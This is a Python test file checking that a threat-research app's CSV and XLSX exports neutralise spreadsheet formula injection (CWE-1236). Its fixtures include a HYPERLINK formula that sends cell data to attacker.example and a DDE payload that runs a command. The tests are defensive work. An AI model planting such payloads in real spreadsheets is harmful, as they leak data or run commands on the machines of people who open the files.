"""Exports never hand Excel / Sheets a formula built from untrusted article text (CWE-1236)."""

import csv
import io
from types import SimpleNamespace

from openpyxl import load_workbook

from app.exports import render

EVIL = ['=HYPERLINK("http://attacker.example/?"&A1,"click")', "+cmd|' /C calc'!A0", "-2+3", "@SUM(1,1)", "\t=1+1"]


def _vm(iocs=(), queries=()):
    return {"r": SimpleNamespace(id="TR-X"), "rec": {"iocs": list(iocs), "hunts": {"queries": list(queries)}}, "ws": None}


def test_sheet_safe():
    for v in EVIL:
        assert render.sheet_safe(v) == "'" + v
    assert render.sheet_safe("evil[.]example") == "evil[.]example" and render.sheet_safe(3) == 3 and render.sheet_safe("") == ""


def test_iocs_csv_neutralises_formulas():
    out = render.iocs_csv(_vm([{"type": "domain", "value": "evil[.]example", "verdict": "malicious", "context": EVIL[0],
                                 "role": EVIL[1], "source_ids": ["S1"], "reputation_summary": EVIL[3]}])).decode("utf-8-sig")
    row = list(csv.reader(io.StringIO(out)))[1]
    assert row[2] == "evil[.]example"  # normal values untouched
    assert all(not c.startswith(render.FORMULA_PREFIXES) for c in row), row


def test_queries_and_period_csv_neutralise_formulas():
    q = {"id": "Q-1", "type": "ttp", "platform": "spl", "title": EVIL[0], "body": "index=x", "techniques": [], "log_sources": [],
         "fp_notes": EVIL[2], "source_ids": []}
    rows = list(csv.reader(io.StringIO(render.queries_csv(_vm(queries=[q])).decode("utf-8-sig"))))
    assert all(not c.startswith(render.FORMULA_PREFIXES) for c in rows[1])
    period = list(csv.reader(io.StringIO(render.period_csv([{"id": "TR-1", "title": EVIL[4]}]).decode("utf-8-sig"))))
    assert period[1][1] == "'" + EVIL[4]


def test_period_xlsx_never_writes_formulas():
    data = render.period_xlsx([{"id": "TR-1", "title": EVIL[0]}], [], [{"research_id": "TR-1", "type": "url", "value": "=1+1"}], [], {"workspace": "=evil()"})
    wb = load_workbook(io.BytesIO(data))
    for ws in wb.worksheets:
        for row in ws.iter_rows():
            for c in row:
                assert c.data_type != "f", (ws.title, c.coordinate, c.value)
    assert wb["Runs"]["B2"].value == "'" + EVIL[0]
